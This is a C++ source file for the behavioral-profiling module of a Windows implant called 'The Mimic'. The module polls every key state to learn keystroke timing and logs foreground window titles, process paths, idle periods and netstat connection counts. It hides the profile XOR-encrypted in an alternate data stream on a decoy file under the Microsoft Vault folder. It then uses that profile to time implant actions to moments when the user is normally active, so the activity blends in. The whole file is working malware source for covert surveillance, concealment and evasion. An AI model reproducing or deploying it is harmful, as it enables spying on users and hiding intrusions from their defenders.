/*
 * The Mimic — Behavioral Profiler (C++ native)
 * Builds statistical model of user activity over 48h.
 * Gates all implant operations via is_normal_window().
 */

#include "mimic.h"
#include <algorithm>
#include <numeric>
#include <deque>

namespace Profiler {

static std::atomic<bool> g_running{false};
static std::thread       g_thread;
static BehaviorProfile*  g_prof = nullptr;

// ---- Keystroke Dynamics ----

static std::deque<double> g_intervals;
static double             g_last_press = 0;
static bool               g_active_keys[256] = {};
static std::mutex         g_ks_lock;
constexpr size_t          KS_WINDOW = 200;

static double PerfTime() {
    static LARGE_INTEGER freq = {};
    if (!freq.QuadPart) QueryPerformanceFrequency(&freq);
    LARGE_INTEGER now;
    QueryPerformanceCounter(&now);
    return (double)now.QuadPart / freq.QuadPart;
}

static void PollKeystrokes() {
    double now = PerfTime();
    for (int vk = 0x08; vk < 0xFF; vk++) {
        SHORT state = GetAsyncKeyState(vk);
        bool pressed = (state & 0x8000) != 0;
        if (pressed && !g_active_keys[vk]) {
            g_active_keys[vk] = true;
            if (g_last_press > 0) {
                double interval = now - g_last_press;
                if (interval > 0.01 && interval < 2.0) {
                    std::lock_guard<std::mutex> lk(g_ks_lock);
                    g_intervals.push_back(interval);
                    if (g_intervals.size() > KS_WINDOW)
                        g_intervals.pop_front();
                }
            }
            g_last_press = now;
        } else if (!pressed && g_active_keys[vk]) {
            g_active_keys[vk] = false;
        }
    }
}

static KeystrokeProfile ComputeKeystrokeProfile() {
    std::lock_guard<std::mutex> lk(g_ks_lock);
    KeystrokeProfile kp = {};
    if (g_intervals.size() < 20) return kp;

    std::vector<double> sorted(g_intervals.begin(), g_intervals.end());
    std::sort(sorted.begin(), sorted.end());

    kp.count = (int)sorted.size();
    kp.p10 = sorted[kp.count / 10];
    kp.p90 = sorted[9 * kp.count / 10];
    kp.median = sorted[kp.count / 2];

    double sum = 0;
    for (auto v : sorted) sum += v;
    kp.mean = sum / kp.count;

    double var = 0;
    for (auto v : sorted) var += (v - kp.mean) * (v - kp.mean);
    kp.stdev = sqrt(var / (kp.count - 1));

    return kp;
}

// ---- Foreground Window ----

ForegroundInfo GetForeground() {
    ForegroundInfo fi = {};
    HWND hwnd = GetForegroundWindow();
    if (!hwnd) return fi;

    GetWindowThreadProcessId(hwnd, &fi.pid);

    // Window title
    int len = GetWindowTextLengthW(hwnd);
    if (len > 0) {
        std::wstring wbuf(len + 1, 0);
        GetWindowTextW(hwnd, &wbuf[0], len + 1);
        fi.title = std::string(wbuf.begin(), wbuf.begin() + len);
    }

    // Process path
    HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, FALSE, fi.pid);
    if (proc) {
        wchar_t buf[512] = {};
        if (GetModuleFileNameExW(proc, NULL, buf, 512)) {
            std::wstring ws(buf);
            fi.exe_path = std::string(ws.begin(), ws.end());
        }
        CloseHandle(proc);
    }
    return fi;
}

// ---- Idle Time ----

DWORD GetIdleMs() {
    LASTINPUTINFO lii = { sizeof(LASTINPUTINFO) };
    GetLastInputInfo(&lii);
    return GetTickCount() - lii.dwTime;
}

// ---- Network Baseline ----

static int CountEstablished() {
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = {};
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    // Create pipe for stdout
    HANDLE rd, wr;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    CreatePipe(&rd, &wr, &sa, 0);
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
    si.dwFlags |= STARTF_USESTDHANDLES;
    si.hStdOutput = wr;
    si.hStdError = wr;

    wchar_t cmd[] = L"netstat -n";
    if (!CreateProcessW(NULL, cmd, NULL, NULL, TRUE,
                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(rd); CloseHandle(wr);
        return -1;
    }
    CloseHandle(wr);

    // Read output
    std::string output;
    char buf[4096];
    DWORD bytesRead;
    while (ReadFile(rd, buf, sizeof(buf), &bytesRead, NULL) && bytesRead)
        output.append(buf, bytesRead);

    CloseHandle(rd);
    WaitForSingleObject(pi.hProcess, 5000);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    // Count ESTABLISHED lines
    int count = 0;
    size_t pos = 0;
    while ((pos = output.find("ESTABLISHED", pos)) != std::string::npos) {
        count++;
        pos += 11;
    }
    return count;
}

// ---- Idle Distribution Tracking ----

struct HourlyIdles {
    std::vector<double> samples;
};
static HourlyIdles g_idle_dist[24];
static std::vector<int> g_net_counts[24];

// ---- Save / Load ----

void Save(const BehaviorProfile* prof) {
    // Serialize to JSON-ish binary format into ADS
    // For brevity, store raw struct bytes + idle distributions
    std::vector<uint8_t> data;

    // Append raw profile struct
    data.resize(sizeof(BehaviorProfile));
    memcpy(data.data(), prof, sizeof(BehaviorProfile));

    // Compute idle stats into the profile
    // (Done during save for simplicity)

    auto key = Ghost::MachineKey();
    auto encrypted = Ghost::XorCrypt(data, key);

    char appdata[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata))) {
        std::string host = std::string(appdata) + "\\Microsoft\\Vault\\activity.dat";
        // Create host file if needed
        HANDLE hf = CreateFileA(host.c_str(), GENERIC_WRITE, 0, NULL,
                                 OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hf != INVALID_HANDLE_VALUE) CloseHandle(hf);
        Ghost::WriteADS(host, Config::STREAM_STATE, encrypted.data(), encrypted.size());
    }
}

bool Load(BehaviorProfile* prof) {
    char appdata[MAX_PATH];
    if (FAILED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appdata)))
        return false;

    std::string host = std::string(appdata) + "\\Microsoft\\Vault\\activity.dat";
    auto encrypted = Ghost::ReadADS(host, Config::STREAM_STATE);
    if (encrypted.empty()) return false;

    auto key = Ghost::MachineKey();
    auto data = Ghost::XorCrypt(encrypted, key);

    if (data.size() >= sizeof(BehaviorProfile)) {
        memcpy(prof, data.data(), sizeof(BehaviorProfile));
        return true;
    }
    return false;
}

// ---- Normal Window Check ----

bool IsModelReady(const BehaviorProfile* prof) {
    double elapsed = difftime(time(NULL), (time_t)prof->start_time);
    return (elapsed / 3600.0) >= Config::LEARN_HOURS;
}

bool IsNormalWindow(const BehaviorProfile* prof) {
    if (!IsModelReady(prof)) return false;

    SYSTEMTIME st;
    GetLocalTime(&st);
    int hour = st.wHour;
    DWORD idle = GetIdleMs();

    // Check 1: Is this hour normally active?
    if (prof->active_hours[hour] < 5) return false;

    // Check 2: Is user currently present?
    if (idle > 300000) return false;

    // Check 3: Is idle pattern consistent?
    if (prof->idle_counts[hour] >= 2) {
        double threshold = prof->idle_means[hour] + 2.0 * prof->idle_stdevs[hour];
        if ((double)idle > threshold) return false;
    }

    return true;
}

// ---- Main Profiling Loop ----

static void ProfileLoop() {
    time_t last_sample = 0;

    while (g_running) {
        // Keystroke polling (fast)
        PollKeystrokes();

        // Periodic sampling (slow)
        time_t now = time(NULL);
        if (now - last_sample >= Config::SAMPLE_INTERVAL_S) {
            last_sample = now;
            SYSTEMTIME st;
            GetLocalTime(&st);
            int hour = st.wHour;

            // Record activity
            DWORD idle = GetIdleMs();
            if (idle < 60000) {
                g_prof->active_hours[hour] += 5;
            }

            // Idle distribution
            g_idle_dist[hour].samples.push_back((double)idle);
            // Keep last 50
            if (g_idle_dist[hour].samples.size() > 50)
                g_idle_dist[hour].samples.erase(g_idle_dist[hour].samples.begin());

            // Compute stats
            auto& s = g_idle_dist[hour].samples;
            if (s.size() >= 2) {
                double sum = 0;
                for (auto v : s) sum += v;
                g_prof->idle_means[hour] = sum / s.size();
                double var = 0;
                for (auto v : s) var += (v - g_prof->idle_means[hour]) *
                                        (v - g_prof->idle_means[hour]);
                g_prof->idle_stdevs[hour] = sqrt(var / (s.size() - 1));
                g_prof->idle_counts[hour] = (int)s.size();
            }

            // Network baseline
            int conns = CountEstablished();
            if (conns >= 0) {
                g_net_counts[hour].push_back(conns);
                if (g_net_counts[hour].size() > 50)
                    g_net_counts[hour].erase(g_net_counts[hour].begin());

                auto& nc = g_net_counts[hour];
                double sum = 0;
                for (auto v : nc) sum += v;
                g_prof->net_profile[hour].mean = sum / nc.size();
                if (nc.size() >= 2) {
                    double var = 0;
                    for (auto v : nc) var += (v - g_prof->net_profile[hour].mean) *
                                             (v - g_prof->net_profile[hour].mean);
                    g_prof->net_profile[hour].stdev = sqrt(var / (nc.size() - 1));
                }
                g_prof->net_profile[hour].samples = (int)nc.size();
            }

            // Update keystroke profile
            g_prof->keystroke = ComputeKeystrokeProfile();

            // Persist periodically
            Save(g_prof);
        }

        Sleep(Config::KEYSTROKE_POLL_MS);
    }
}

// ---- Start / Stop ----

void Start(BehaviorProfile* prof) {
    g_prof = prof;
    if (prof->start_time == 0)
        prof->start_time = (double)time(NULL);
    g_running = true;
    g_thread = std::thread(ProfileLoop);
}

void Stop() {
    g_running = false;
    if (g_thread.joinable()) g_thread.join();
}

} // namespace Profiler
